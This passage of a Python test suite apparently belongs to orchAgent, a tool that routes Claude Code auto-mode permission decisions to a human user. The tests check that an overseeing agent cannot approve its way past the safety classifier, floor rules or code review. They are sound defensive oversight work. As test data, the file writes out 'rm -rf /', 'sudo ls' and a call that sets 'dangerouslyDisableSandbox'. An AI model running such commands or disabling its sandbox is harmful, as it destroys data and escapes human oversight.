"""Managed sessions in Claude Code's auto mode: its classifier judges ordinary calls, what it blocks goes to the user,
and orchAgent's own rules (floor, deny, changed code) never depend on it."""
import json
import os
import subprocess
import sys
import threading
import unittest
from unittest import mock

from tests.helpers import TempConfig
from tests.test_cli import run_cli
from tests.test_early_gate import HOOK, EarlyGateBase, judge_says
from tests.test_gate import FakeTime
from tests import test_attention, test_tmux_sessions
from orchagent import automode, cli, config, events, gate, launcher, policy, queue, relay, review, sessions, store

JUDGE, ALLOW, FLOOR, DENY = "touch x", "ls", "git push", "rm -rf /"
REASON = "it changes a device"


class AutoBase(EarlyGateBase):
    def event(self, cmd=JUDGE, tool="Bash", mode="auto", **kw):
        return super().event(cmd, tool, mode, **kw)

    def block(self, ev=None, reason=REASON):
        """The classifier blocks a call, after PreToolUse left it to it."""
        gate.permission_denied(self.cfg, {**(ev or self.event()), "reason": reason})

    def switch(self, new="s2"):
        """What /clear does: the same managed session under a new id."""
        with sessions.registry(self.cfg) as reg:
            reg[0]["previousIds"], reg[0]["sessionId"] = [reg[0]["sessionId"]], new

    def categories(self):
        return [(i["category"], i["status"]) for i in self.items()]


class VerdictTest(AutoBase):
    """Each verdict in each mode, for a call nobody has decided."""

    def outcome(self, cmd, mode):
        out = self.pre(self.event(cmd, mode=mode))
        return self.verdict(out)[0] if out else None

    def test_auto(self):
        for cmd, outcome, items in ((ALLOW, None, []), (JUDGE, None, []), (DENY, "deny", []),
                                    (FLOOR, "deny", [("floor", "escalated")])):
            with self.subTest(cmd=cmd):
                self.assertEqual(self.outcome(cmd, "auto"), outcome)
                self.assertEqual(self.categories(), items)

    def test_other_modes_ask_the_master(self):
        for mode in ("acceptEdits", "default"):
            with self.subTest(mode=mode):
                self.assertIsNone(self.outcome(ALLOW, mode))
                self.assertEqual(self.outcome(DENY, mode), "deny")
                self.assertEqual(self.outcome(JUDGE, mode), "deny")
                self.assertEqual(self.outcome(FLOOR, mode), "deny")
                self.assertEqual({i["category"] for i in self.items()}, {"judge", "floor"})

    def test_unfinished_check_is_not_left_to_the_classifier(self):
        for rule in gate.UNFINISHED:
            with self.subTest(rule=rule), \
                    mock.patch.object(policy, "evaluate", return_value=policy.Verdict("judge", rule)):
                self.assertEqual(self.outcome(JUDGE, "auto"), "deny")

    def test_a_masters_approval_is_no_way_past_the_classifier(self):
        self.pre(self.event(mode="acceptEdits"))
        self.decide()  # the master, for the mode it was in
        self.assertIsNone(self.outcome(JUDGE, "auto"))
        self.assertFalse(self.items()[0].get("consumed"))

    def test_a_denial_counts_whoever_gave_it(self):
        self.pre(self.event(mode="acceptEdits"))
        self.decide("deny", reason="use make")
        self.assertIn("use make", self.verdict(self.pre())[1])


class JoinedVerdictTest(VerdictTest):
    """A session the user started, in a terminal or the desktop app."""
    kind = "joined"

    def test_other_modes_ask_the_master(self):
        self.assertIsNone(self.outcome(JUDGE, "acceptEdits"))  # PermissionRequest asks

    def test_unfinished_check_is_not_left_to_the_classifier(self):
        with mock.patch.object(policy, "evaluate", return_value=policy.Verdict("judge", gate.UNFINISHED[0])):
            self.assertEqual(self.outcome(JUDGE, "auto"), "ask")

    def test_a_masters_approval_is_no_way_past_the_classifier(self):
        self.pr(self.event(mode="acceptEdits"))
        self.decide()
        self.assertIsNone(self.outcome(JUDGE, "auto"))

    def test_a_denial_counts_whoever_gave_it(self):
        self.pr(self.event(mode="acceptEdits"))
        self.decide("deny", reason="use make")
        self.assertIn("use make", self.verdict(self.pre())[1])


class BackgroundVerdictTest(JoinedVerdictTest):
    kind = "background"

    def test_unfinished_check_is_not_left_to_the_classifier(self):
        VerdictTest.test_unfinished_check_is_not_left_to_the_classifier(self)


class BlockedTest(AutoBase):
    def test_a_block_is_one_item_for_the_user(self):
        self.assertIsNone(self.pre())
        self.block()
        self.block(self.event(description="again", timeout=5))
        self.block({**self.event(), "tool_input": {"command": JUDGE, "description": "third"}})
        item, = self.items()
        self.assertEqual((item["category"], item["status"], item["tool"]), ("auto", "escalated", "Bash"))
        self.assertEqual(item["escalation"]["by"], "gate")
        self.assertIn(REASON, item["escalation"]["why"])
        self.assertEqual(item["cwd"], str(self.repo))

    def test_parallel_blocks_are_one_item(self):
        ts = [threading.Thread(target=self.block) for _ in range(8)]
        [t.start() for t in ts]
        [t.join() for t in ts]
        self.assertEqual(len(self.items()), 1)

    def test_the_users_approval_is_used_once(self):
        self.block()
        self.decide(by="user")
        self.assertEqual(self.notices, [f"[orchAgent] {self.items()[0]['id']} approved (once): retry the same call "
                                        f"from {self.repo} on branch feat"])
        self.assertIsNone(self.pre(self.event("touch y")))  # another call
        self.assertEqual(self.verdict(self.pre())[0], "allow")
        self.assertTrue(self.items()[0]["consumed"])
        self.assertIsNone(self.pre())
        self.block()
        self.assertEqual(len(self.items()), 2)  # a new request

    def test_a_block_that_comes_after_the_approval_adds_nothing(self):
        self.block()
        self.decide(by="user")
        self.block()  # a parallel call
        self.assertEqual(len(self.items()), 1)

    def test_a_call_that_policy_allows(self):
        self.block(self.event(ALLOW))
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(self.event(ALLOW)))[0], "allow")

    def test_only_the_user_can_approve(self):
        self.block()
        p = self.items()[0]["id"]
        for by in ("master", "judge"):
            with self.subTest(by=by), self.assertRaisesRegex(ValueError, "only the user|judge only decides"):
                queue.decide(self.cfg, p, "allow", "once", by, "fine")
        with self.assertRaisesRegex(ValueError, "once"):
            queue.decide(self.cfg, p, "allow", "session", "user", "fine")
        code, _, err = run_cli("decide", p, "allow", "routine", sid=None)
        self.assertEqual(code, 1)
        self.assertIn("only the user can approve it", err)
        self.assertEqual(self.items()[0]["status"], "escalated")
        self.assertEqual(self.verdict(self.pre())[0], "deny")

    def test_the_master_may_deny_with_advice(self):
        self.block()
        self.decide("deny", reason="write to build/ instead")
        self.assertIn("write to build/ instead", self.notices[0])
        self.assertIn("write to build/ instead", self.verdict(self.pre())[1])

    def test_the_reason_survives_an_escalation(self):
        self.block()
        queue.escalate(self.cfg, self.items()[0]["id"], "looks fine to me", by="master")
        why = self.items()[0]["escalation"]["why"]
        self.assertTrue("looks fine to me" in why and REASON in why, why)

    def test_a_retry_while_it_is_open_is_not_a_new_try(self):
        self.block()
        for change in ({}, {"tool_input": {"command": JUDGE, "run_in_background": True}}):
            d, why = self.verdict(self.pre(self.event(**change)))
            self.assertEqual(d, "deny")
            self.assertTrue("p1" in why and "alice's approval" in why, why)
        with mock.patch.object(gate, "_branch", return_value=None):  # also when the branch isn't found
            self.assertEqual(self.verdict(self.pre())[0], "deny")
        self.assertEqual(len(self.items()), 1)

    def test_after_a_denial_the_user_is_asked_again(self):
        for by, mode in (("user", "auto"), ("master", "auto"), ("user", "acceptEdits")):
            with self.subTest(by=by, mode=mode):
                ev = self.event(f"touch {by}{mode}")
                self.block(ev)
                self.decide("deny", by=by, reason="use make")
                n = len(self.items())
                ev["permission_mode"] = mode
                self.assertIn("use make", self.verdict(self.pre(ev))[1])
                self.assertEqual(self.verdict(self.pre(ev))[0], "deny")
                self.assertEqual(self.verdict(self.pre(ev))[0], "deny")
                self.assertEqual(self.categories()[n:], [("auto", "escalated")])
                self.assertIn("use make", self.items()[-1]["escalation"]["why"])
                self.decide(by="user")
                self.assertEqual(self.verdict(self.pre(ev))[0], "allow")

    def test_a_decision_that_comes_in_as_it_is_filed_again(self):
        self.block()
        self.decide("deny", by="user", reason="no")
        self.pre()
        with mock.patch.object(gate, "_file_stopped", return_value=None):
            for mode in ("auto", "acceptEdits"):
                self.assertEqual(self.verdict(self.pre(self.event(mode=mode)))[0], "deny")

    def test_a_denied_call_that_policy_allows_in_another_mode(self):
        self.block(self.event(ALLOW))
        self.decide("deny", by="user")
        for _ in range(3):
            self.assertEqual(self.verdict(self.pre(self.event(ALLOW, mode="acceptEdits")))[0], "deny")
        self.assertEqual(self.categories(), [("auto", "decided"), ("auto", "escalated")])

    def test_a_delegation_does_not_cover_it(self):
        policy.add_delegation(self.cfg, "demo-app", "push yourself", allow_floor=["push"])
        self.block(self.event(FLOOR))
        with self.assertRaisesRegex(ValueError, "only the user"):
            self.decide()
        self.assertIn("p1", self.verdict(self.pre(self.event(FLOOR)))[1])
        self.assertEqual(len(self.items()), 1)

    def test_the_loser_of_two_identical_calls_hears_why(self):
        self.block()
        self.decide("deny", by="user", reason="use make")
        real = queue.claim

        def beaten(cfg, item_id, **kw):
            real(cfg, item_id)
            return real(cfg, item_id, **kw)
        for run, verdict in ((self.pre, self.verdict), (self.pr, self.pr_verdict)):
            queue._update(self.cfg, "p1", lambda i: i.pop("consumed", None))
            with mock.patch.object(queue, "claim", side_effect=beaten):
                d, why = verdict(run())
            self.assertEqual(d, "deny")
            self.assertIn("use make", why)

    def test_a_decision_that_changes_as_it_is_claimed(self):
        """The approval that took the denial's place wasn't checked for this call: it doesn't serve."""
        self.pre(self.event(mode="acceptEdits"))
        self.decide("deny", by="user", reason="no")
        real = queue.claim

        def changed(cfg, item_id, **kw):
            queue.decide(cfg, item_id, "allow", "once", "user", "yes")
            return real(cfg, item_id, **kw)
        with mock.patch.object(queue, "claim", side_effect=changed):
            self.assertIsNone(self.pre())  # an ordinary approval is no way past the classifier

    def test_no_verdict_is_no_block(self):
        for reason in ("Classifier unavailable - blocking for safety",
                       "Auto mode could not evaluate this action and is blocking it for safety"):
            self.block(reason=reason)
        self.assertEqual(self.items(), [])
        self.assertIsNone(self.pre())
        for n, reason in enumerate(("The user said: Classifier unavailable", "", "Auto mode could not verify it"), 1):
            self.block(self.event(f"touch {n}"), reason=reason)
            self.assertEqual(len(self.items()), n)

    def test_a_conversation_too_long_for_the_check(self):
        text = ("Auto mode classifier transcript exceeded context window, so this action was not reviewed and did not run. "
                "Nobody can approve it here. Shorten the conversation or start a new session to continue.")
        for _ in range(3):
            self.block(reason=text)
        self.assertEqual(self.items(), [])
        note, = self.notices  # at the first one, once
        self.assertIn("/compact", note)
        self.assertIn("alice", note)
        self.assertIn("/compact", automode.down(sessions.live_get(self.cfg, "s1")))
        self.block(reason="Classifier unavailable")
        self.block(reason=text + " Also: it deletes files")
        self.assertEqual(len(self.items()), 1)

    def test_denied_by_the_user_stays_the_users_in_another_mode(self):
        for run in (self.pre, self.pr):
            with self.subTest(run.__name__):
                ev = self.event(f"touch {run.__name__}", mode="acceptEdits")
                self.block({**ev, "permission_mode": "auto"})
                self.decide("deny", by="user", reason="no")
                run(ev)
                run(ev)
                self.assertEqual(self.categories()[-1], ("auto", "escalated"))
                with self.assertRaises(ValueError):
                    self.decide()

    def test_the_reason_is_there_from_the_start(self):
        with mock.patch.object(queue, "escalate", side_effect=OSError):
            self.block()
        self.assertIn(REASON, self.items()[0]["escalation"]["why"])
        self.assertEqual(self.items()[0]["status"], "escalated")

    def test_a_held_lock_is_logged(self):
        p = self.cfg.state_dir / "locks"
        p.mkdir(exist_ok=True)
        with store.locked(p / "auto-blocked", None, write=False):
            env = dict(os.environ, ORCH_CONFIG=str(self.t.path), ORCH_HEADLESS="0")
            subprocess.run([sys.executable, str(HOOK), "PermissionDenied"], input=json.dumps(self.event()), text=True,
                           capture_output=True, timeout=10, env=env)
        self.assertIn("HookTimeout", (self.cfg.state_dir / "hook-errors.log").read_text())

    def test_clear_between_block_and_approval(self):
        self.block()
        self.switch()
        ev = self.event(session_id="s2")
        self.block(ev)
        self.assertEqual(len(self.items()), 1)
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(ev))[0], "allow")
        self.assertIsNone(self.pre(ev))

    def test_an_mcp_tool(self):
        ev = self.event(tool="mcp__mail__send", tool_input={"to": "bob", "text": "hi"})
        self.assertIsNone(self.pre(ev))
        self.block(ev)
        self.decide(by="user")
        self.assertIsNone(self.pre({**ev, "tool_input": {"to": "eve", "text": "hi"}}))
        self.assertEqual(self.verdict(self.pre(ev))[0], "allow")

    def test_a_tool_that_no_other_mode_asks_about(self):
        ev = self.event(tool="Skill", tool_input={"skill": "x"})
        self.block(ev)
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(ev))[0], "allow")

    def test_another_session_cannot_use_it(self):
        sessions.register(self.cfg, "s9", "other", str(self.repo), self.kind)
        self.block()
        self.decide(by="user")
        self.assertIsNone(self.pre(self.event(session_id="s9")))

    def test_the_item_closes_when_a_later_try_ran(self):
        self.block()
        self.assertEqual(self.hook("PostToolUse", self.event()), "")
        self.assertEqual(self.items()[0]["status"], "answered_locally")

    def hook(self, name, payload):
        e = dict(os.environ, ORCH_CONFIG=str(self.t.path), ORCH_HEADLESS="0")
        r = subprocess.run([sys.executable, str(HOOK), name], input=json.dumps(payload), capture_output=True, text=True,
                           env=e, timeout=30)
        self.assertEqual(r.returncode, 0, r.stderr)
        return r.stdout

    def test_through_the_hook(self):
        ev = self.event()
        self.assertEqual(self.hook("PreToolUse", ev), "")
        self.assertEqual(self.hook("PermissionDenied", {**ev, "reason": REASON}), "")
        self.assertEqual(self.categories(), [("auto", "escalated")])
        self.decide(by="user")
        self.assertEqual(self.verdict(json.loads(self.hook("PreToolUse", ev)))[0], "allow")
        self.assertEqual(self.hook("PreToolUse", ev), "")


class DelegationTest(AutoBase):
    """The user lets the master decide what would be a floor call: then it does in auto mode too."""

    def setUp(self):
        super().setUp()
        self.d = policy.add_delegation(self.cfg, "demo-app", "push yourself", allow_floor=["push"])
        self.push = self.event(FLOOR)

    def queued(self):
        self.assertEqual(self.verdict(self.pre(self.push))[0], "deny")
        item = self.items()[-1]
        self.assertEqual((item["category"], item["status"], item["rule"]), ("judge", "pending", "delegated:d1"))
        return item["id"]

    def test_queued_then_approved_once(self):
        p = self.queued()
        self.assertEqual(self.queued(), p)
        self.decide()
        self.assertEqual(self.verdict(self.pre(self.push))[0], "allow")
        self.assertNotEqual(self.queued(), p)

    def test_the_user_at_the_session_changes_nothing(self):
        sessions.live_update(self.cfg, "s1", lastPromptAt=store.now(), turnBy="human")
        self.queued()

    def test_only_the_same_call(self):
        self.queued()
        self.decide()
        sub = self.repo / "sub"
        sub.mkdir()
        self.assertEqual(self.verdict(self.pre({**self.push, "cwd": str(sub)}))[0], "deny")
        self.assertFalse(self.items()[0].get("consumed"))

    def test_denied(self):
        self.queued()
        self.decide("deny", reason="tests first")
        self.assertIn("tests first", self.verdict(self.pre(self.push))[1])
        self.queued()

    def test_revoked_before_the_retry(self):
        self.queued()
        self.decide()
        policy.revoke_delegation(self.cfg, "d1")
        self.assertEqual(self.verdict(self.pre(self.push))[0], "deny")
        self.assertEqual(self.categories()[-1], ("floor", "escalated"))
        with self.assertRaisesRegex(ValueError, "only the user"):
            self.decide()
        policy.add_delegation(self.cfg, "demo-app", "push again", allow_floor=["push"])
        self.assertEqual(self.verdict(self.pre(self.push))[0], "deny")  # given under another permission
        self.assertFalse(self.items()[0].get("consumed"))

    def test_the_offline_judge_is_not_asked(self):
        self.offline()
        calls = []
        self.pre(self.push, judge=judge_says("allow", calls))
        self.assertEqual((calls, self.items()[0].get("decision")), ([], None))

    def test_an_ordinary_approval_does_not_serve(self):
        queue.create(self.cfg, "permission", "s1", "demo-app", tool="Bash", input={"command": FLOOR}, cwd=str(self.repo),
                     branch="feat", category="judge", rule="judge")
        self.decide()
        self.queued()

    def test_out_of_scope(self):
        self.assertEqual(self.verdict(self.pre(self.event("sudo ls")))[0], "deny")
        self.assertEqual(self.categories(), [("floor", "escalated")])
        self.assertIsNone(self.pre())
        self.assertIsNone(self.pre(self.event(ALLOW)))

    def test_with_a_part_nobody_would_see(self):
        """The classifier knows nothing of the delegation, and the master's approval would skip it for the other part."""
        for cmd in (f"{FLOOR} && {JUDGE}", f"{JUDGE} && {FLOOR}", f"{JUDGE}; ls; {FLOOR}"):
            with self.subTest(cmd):
                d, why = self.verdict(self.pre(self.event(cmd)))
                self.assertEqual(d, "deny")
                self.assertIn("by itself", why)
                self.assertEqual(self.items(), [])
        self.assertEqual(self.verdict(self.pre(self.event(f"git add -A && {FLOOR} && ls")))[0], "deny")
        self.assertEqual(self.items()[0]["rule"], "delegated:d1")

    def test_through_the_hook(self):
        if self.kind != "tmux":
            self.assertEqual(self.verdict(json.loads(BlockedTest.hook(self, "PreToolUse", self.push)))[0], "deny")
            self.decide()
            self.assertEqual(self.verdict(json.loads(BlockedTest.hook(self, "PreToolUse", self.push)))[0], "allow")


class DelegationTmuxTest(DelegationTest):
    def test_decided_during_the_hold(self):
        self.assertEqual(self.verdict(self.pre(self.push, self.deciding()))[0], "allow")
        self.assertEqual(self.notices, [])

    def test_revoked_during_the_hold(self):
        def both(n):
            if n == 2:
                policy.revoke_delegation(self.cfg, "d1")
                self.decide()
        self.assertEqual(self.verdict(self.pre(self.push, FakeTime(both)))[0], "deny")
        self.assertFalse(self.items()[0].get("consumed"))


    def test_another_part_after_the_hold(self):
        real = policy.evaluate

        def later(*a):
            v = real(*a)
            return policy.Verdict("judge", "judge", ("delegated:d1",)) if self.items() else v
        with mock.patch.object(policy, "evaluate", side_effect=later):
            d, why = self.verdict(self.pre(self.push, self.deciding()))
        self.assertEqual(d, "deny")
        self.assertIn("by itself", why)
        self.assertFalse(self.items()[0].get("consumed"))


class DelegationJoinedTest(DelegationTest):
    kind = "joined"

    def test_master_offline_asks_in_the_session(self):
        self.offline()
        self.assertEqual(self.verdict(self.pre(self.push))[0], "ask")


class DelegationBackgroundTest(DelegationTest):
    kind = "background"


class OtherModeTest(AutoBase):
    """The mode changed after a block: that must not take the call from the user to the master."""

    def test_an_open_item_still_holds_the_call(self):
        for kind in ("tmux", "joined"):
            for cmd in (JUDGE, ALLOW):
                with self.subTest(kind=kind, cmd=cmd):
                    with sessions.registry(self.cfg) as reg:
                        reg[0]["kind"] = kind
                    self.block(self.event(cmd))
                    n = len(self.items())
                    d, why = self.verdict(self.pre(self.event(cmd, mode="acceptEdits")))
                    self.assertEqual(d, "deny")
                    self.assertIn("alice's approval", why)
                    self.assertEqual(len(self.items()), n)

    def test_no_approval_of_the_masters_passes_the_open_item(self):
        self.pre(self.event(mode="acceptEdits"))
        self.block()
        self.decide(which=0)  # the master's own, older request
        for kind in ("tmux", "joined"):
            with self.subTest(kind):
                with sessions.registry(self.cfg) as reg:
                    reg[0]["kind"] = kind
                for out in (self.verdict(self.pre(self.event(mode="acceptEdits"))),
                            self.pr_verdict(self.pr(self.event(mode="acceptEdits")))):
                    self.assertEqual(out[0], "deny")
                    self.assertIn("alice's approval", out[1])
        self.block(self.event(ALLOW))
        self.assertEqual(self.pr_verdict(self.pr(self.event(ALLOW, mode="acceptEdits")))[0], "deny")

    def test_blocked_while_the_master_decides(self):
        """A parallel call was blocked and the mode changed while this one was held for the master."""
        def now():
            self.block()
            queue.decide(self.cfg, self.items()[0]["id"], "allow", "once", "master", "fine")
        for hook, verdict in ((self.pre, self.verdict), (self.pr, self.pr_verdict)):
            with self.subTest(hook.__name__):
                ev = self.event(mode="acceptEdits")
                ft = FakeTime(lambda n: now() if n == 2 else None)
                self.assertEqual(verdict(hook(ev, ft))[0], "deny")
                for i in self.items():
                    (self.cfg.state_dir / "queue" / f"{i['id']}.json").unlink()

    def test_the_approval_works_there_too(self):
        self.block()
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(self.event(mode="default")))[0], "allow")


class FloorTest(AutoBase):
    def verdict_is(self, category, rule="x"):
        return mock.patch.object(policy, "evaluate", return_value=policy.Verdict(category, rule))

    def test_an_auto_approval_never_unlocks_a_floor_call(self):
        for mode in ("auto", "acceptEdits"):
            with self.subTest(mode=mode):
                ev = self.event(f"touch {mode}", mode=mode)
                self.block(ev)
                self.decide(by="user")
                n = len(self.items())
                with self.verdict_is("floor", "floor:push"):
                    self.assertEqual(self.verdict(self.pre(ev))[0], "deny")
                    self.assertEqual(self.pr_verdict(self.pr(ev))[0], "deny")
                self.assertEqual([i["category"] for i in self.items()[n:]], ["floor"])
                self.assertFalse(self.items()[n - 1].get("consumed"))

    def test_an_open_auto_item_does_not_stand_in_for_a_floor_one(self):
        self.block()
        with self.verdict_is("floor", "floor:push"):
            self.pre()
            self.assertEqual([i["category"] for i in self.items()], ["auto", "floor"])
            self.decide(by="user", which=0)
            self.assertEqual(self.verdict(self.pre())[0], "deny")
            self.decide(by="user", which=1)
            self.assertEqual(self.verdict(self.pre())[0], "allow")

    def test_a_floor_approval_never_unlocks_an_auto_call(self):
        with self.verdict_is("floor", "floor:push"):
            self.pre()
        self.decide(by="user")
        with self.verdict_is("judge"):
            self.assertIsNone(self.pre())
            self.block()
        self.assertEqual([i["category"] for i in self.items()], ["floor", "auto"])
        self.assertFalse(self.items()[0].get("consumed"))


class ReviewTest(AutoBase):
    """Changed code goes to the master, whose approval says that the code is fine: not that the call may skip the
    classifier."""
    RV = {"report": [{"file": "a.py", "line": 1, "why": "x", "text": "y"}], "flagged": 1, "hashes": {"a.py": "h1"},
          "leftOut": {}, "common": "/r", "at": 1.0}

    def setUp(self):
        super().setUp()
        self.flagged = True
        for name, new in (("check_run", lambda *a, **k: self.RV if self.flagged else None),
                          ("accept", lambda *a: setattr(self, "flagged", False))):
            p = mock.patch.object(review, name, side_effect=new)
            p.start()
            self.addCleanup(p.stop)
        self.call = self.event("pytest")

    def test_the_master_reviews_then_the_classifier_decides(self):
        self.assertEqual(self.verdict(self.pre(self.call))[0], "deny")
        self.assertEqual(self.categories(), [("judge", "pending")])
        self.decide()
        self.assertIsNone(self.pre(self.call))
        self.assertTrue(self.items()[0]["consumed"])
        # the classifier pauses instead: the master's approval is not used for that
        with mock.patch.object(gate, "is_interactive", return_value=False):
            self.assertEqual(self.pr_verdict(self.pr(self.call))[0], "deny")
        self.assertEqual(self.items()[-1]["category"], "auto")

    def test_blocked_then_changed(self):
        self.flagged = False
        self.assertIsNone(self.pre(self.call))
        self.block(self.call)
        self.decide(by="user")
        self.flagged = True
        self.assertEqual(self.verdict(self.pre(self.call))[0], "deny")
        self.assertEqual([i["category"] for i in self.items()], ["auto", "judge"])
        self.decide()
        # the user approved the code as it was: the master's yes to the new code doesn't answer for them
        self.assertEqual(self.verdict(self.pre(self.call))[0], "deny")
        self.assertEqual([(i["category"], bool(i.get("consumed"))) for i in self.items()],
                         [("auto", False), ("judge", True), ("auto", False)])
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(self.call))[0], "allow")

    def test_approved_after_the_change_was_flagged(self):
        self.flagged = False
        self.block(self.call)
        self.flagged = True
        self.pre(self.call)
        with self.assertRaisesRegex(queue.Changed, "changed and ask again"):
            self.decide(by="user", which=0)
        why = self.items()[0]["escalation"]["why"]
        self.assertTrue("code it runs has changed" in why and REASON in why, why)
        self.decide(by="user", which=0, rev=1)
        self.assertEqual(self.verdict(self.pre(self.call))[0], "deny")  # the master hasn't reviewed it yet
        self.decide(which=1)
        self.assertEqual(self.verdict(self.pre(self.call))[0], "allow")

    def test_blocked_then_another_mode_then_reviewed(self):
        self.flagged = False
        self.block(self.call)
        self.flagged = True
        for mode in ("acceptEdits", "bypassPermissions"):
            with self.subTest(mode):
                ev = {**self.call, "permission_mode": mode}
                self.assertEqual(self.verdict(self.pre(ev))[0], "deny")
                self.decide()  # the master, on the code
                d, why = self.verdict(self.pre(ev))
                self.assertEqual(d, "deny")
                self.assertIn("alice's approval", why)
                self.assertEqual(self.pr_verdict(self.pr(ev))[0], "deny")
                self.flagged = True
        self.flagged = False
        self.decide(by="user", which=0, rev=1)
        self.assertEqual(self.pr_verdict(self.pr({**self.call, "permission_mode": "acceptEdits"}))[0], "allow")

    def test_the_users_approval_of_changed_code_in_another_folder(self):
        self.pre(self.call)
        self.decide(by="user")
        self.assertIsNone(self.pre({**self.call, "cwd": str(self.t.root)}))  # reviewed; the classifier's

    def test_the_users_approval_at_the_dialog_is_for_the_same_call(self):
        self.pre(self.call)
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(self.call))[0], "allow")
        self.assertEqual(self.pr_verdict(self.pr({**self.call, "cwd": str(self.t.root)}))[0], "deny")
        self.assertEqual(self.pr_verdict(self.pr(self.call))[0], "allow")

    def test_the_users_own_approval_is_enough(self):
        self.pre(self.call)
        self.decide(by="user")
        self.assertEqual(self.verdict(self.pre(self.call))[0], "allow")

    def test_changed_code_at_the_dialog_is_not_the_masters_to_allow(self):
        ft = FakeTime(lambda n: self.decide())
        self.assertEqual(self.pr_verdict(self.pr(self.call, ft))[0], "deny")
        self.assertEqual((ft.ticks, self.categories()), (0, [("judge", "pending")]))


class AskedTest(AutoBase):
    """PermissionRequest in auto mode: it paused, or the path or the user's own rule needs a yes."""

    def test_it_goes_to_the_user(self):
        for cmd in (JUDGE, ALLOW):
            with self.subTest(cmd=cmd):
                b, why = self.pr_verdict(self.pr(self.event(cmd)))
                self.assertEqual(b, "deny")
                self.assertIn("alice's approval", why)
                item = self.items()[-1]
                self.assertEqual((item["category"], item["status"]), ("auto", "escalated"))
                self.pr(self.event(cmd))
        self.assertEqual(len(self.items()), 2)

    def test_the_user_answers_during_the_hold(self):
        self.assertEqual(self.pr_verdict(self.pr(ft=self.deciding(by="user")))[0], "allow")
        self.assertEqual(self.notices, [])
        self.assertIsNone(self.pre())

    def test_the_offline_judge_is_not_asked(self):
        self.offline()
        calls = []
        self.assertEqual(self.pr_verdict(self.pr(judge=judge_says("allow", calls)))[0], "deny")
        self.assertEqual((calls, self.categories()), ([], [("auto", "escalated")]))

    def test_it_is_held_as_long_as_the_hook_may(self):
        for offline in (False, True):
            ft = FakeTime(None if offline else self.beat)
            if offline:
                self.offline()
            self.pr(ft=ft)
            self.assertGreaterEqual(ft.t - 1000, gate.PR_BUDGET - 11)

    def test_the_sessions_own_reports_pass(self):
        for cmd in ("orch status x", "orch done 'all 12 pass'", 'orch ask "a or b?" --options "a|b"'):
            with self.subTest(cmd):
                self.assertEqual(self.pr_verdict(self.pr(self.event(cmd)))[0], "allow")
        self.assertEqual(self.items(), [])
        self.assertEqual(self.pr_verdict(self.pr(self.event("orch status 'a > b' 2>&1 >/dev/null")))[0], "allow")
        for cmd in ("orch status x && ls", "orch decide p1 allow", "orch status x > notes", "{ orch status x; } >> notes",
                    "orch status x 2> notes"):
            with self.subTest(cmd):
                self.assertEqual(self.pr_verdict(self.pr(self.event(cmd)))[0], "deny")
        ev = self.event("orch done x")
        self.block(ev)
        self.assertEqual(self.pr_verdict(self.pr(ev))[0], "deny")
        self.decide("deny", by="user", reason="no")
        for _ in range(2):
            self.assertEqual(self.pr_verdict(self.pr(ev))[0], "deny")

    def test_a_block_and_a_pause_share_one_item(self):
        self.block()
        self.pr()
        self.assertEqual(len(self.items()), 1)

    def test_the_masters_approval_does_not_answer_it(self):
        self.pre(self.event(mode="acceptEdits"))
        self.decide()
        self.assertEqual(self.pr_verdict(self.pr())[0], "deny")

    def test_the_users_ask_rule_after_an_approved_retry(self):
        self.block()
        self.decide(by="user")
        ev = self.event(prompt_id="t1")
        self.assertEqual(self.verdict(self.pre(ev))[0], "allow")
        self.assertEqual(self.pr_verdict(self.pr(ev))[0], "allow")  # the same call
        self.assertEqual(self.pr_verdict(self.pr(ev))[0], "deny")

    def test_deny_and_floor_as_ever(self):
        self.assertEqual(self.pr_verdict(self.pr(self.event(DENY)))[0], "deny")
        self.assertEqual(self.items(), [])
        self.assertEqual(self.pr_verdict(self.pr(self.event(FLOOR)))[0], "deny")
        self.assertEqual(self.categories(), [("floor", "escalated")])

    def test_the_user_at_the_session_gets_the_dialog(self):
        sessions.live_update(self.cfg, "s1", lastPromptAt=store.now(), turnBy="human")
        self.assertIsNone(self.pr())
        self.assertEqual(self.items(), [])


class AskedJoinedTest(AutoBase):
    kind = "joined"

    def test_master_offline_leaves_it_to_the_dialog(self):
        self.offline()
        self.assertIsNone(self.pr(judge=judge_says("allow")))
        self.assertEqual(self.categories(), [("auto", "prompted")])


class SameCallTest(AutoBase):
    """The user's approval covers the call they saw: its folder, its branch and all of its input."""

    def variants(self):
        sub = self.repo / "sub"
        sub.mkdir(exist_ok=True)
        yield "folder", {"cwd": str(sub)}
        yield "background", {"tool_input": {"command": JUDGE, "run_in_background": True}}
        yield "unsandboxed", {"tool_input": {"command": JUDGE, "dangerouslyDisableSandbox": True}}
        yield "spaces", {"tool_input": {"command": JUDGE.replace(" ", "  ")}}

    def test_auto_approval(self):
        self.block()
        self.decide(by="user")
        for name, change in self.variants():
            for mode in ("auto", "acceptEdits"):
                with self.subTest(name, mode=mode):
                    ev = self.event(mode=mode, **change)
                    self.assertNotEqual((self.pre(ev) or {}).get("hookSpecificOutput", {}).get("permissionDecision"),
                                        "allow")
                    self.assertEqual(self.pr_verdict(self.pr(ev))[0], "deny")
                    self.assertFalse(self.items()[0].get("consumed"))
        same = self.event(tool_input={"command": JUDGE, "description": "again", "timeout": 9, "run_in_background": False})
        self.assertEqual(self.verdict(self.pre(same))[0], "allow")

    def test_a_link_to_the_same_folder(self):
        self.block()
        self.decide(by="user")
        link = self.t.root / "Projects" / "link"
        link.symlink_to(self.repo)
        self.assertEqual(self.verdict(self.pre(self.event(cwd=str(link))))[0], "allow")

    def test_another_call_files_its_own_request(self):
        self.block()
        for n, (name, change) in enumerate(self.variants(), 2):
            with self.subTest(name):
                self.block(self.event(**change))
                self.block(self.event(**change))
                self.assertEqual(len(self.items()), n)

    def test_two_open_approvals_each_serve_their_own(self):
        other = self.event(cwd=str(self.t.root))
        self.block()
        self.block(other)
        self.decide(by="user", which=0)
        self.decide(by="user", which=1)
        self.assertEqual(self.verdict(self.pre())[0], "allow")
        self.assertEqual(self.verdict(self.pre(other))[0], "allow")

    def test_an_mcp_tools_input_counts_in_full(self):
        def ev(**extra):
            return self.event(tool="mcp__x__run", tool_input={"to": "bob", **extra})
        self.block(ev(description="one", timeout=1))
        self.decide(by="user")
        for change in ({"description": "two", "timeout": 1}, {"description": "one", "timeout": 2}, {}):
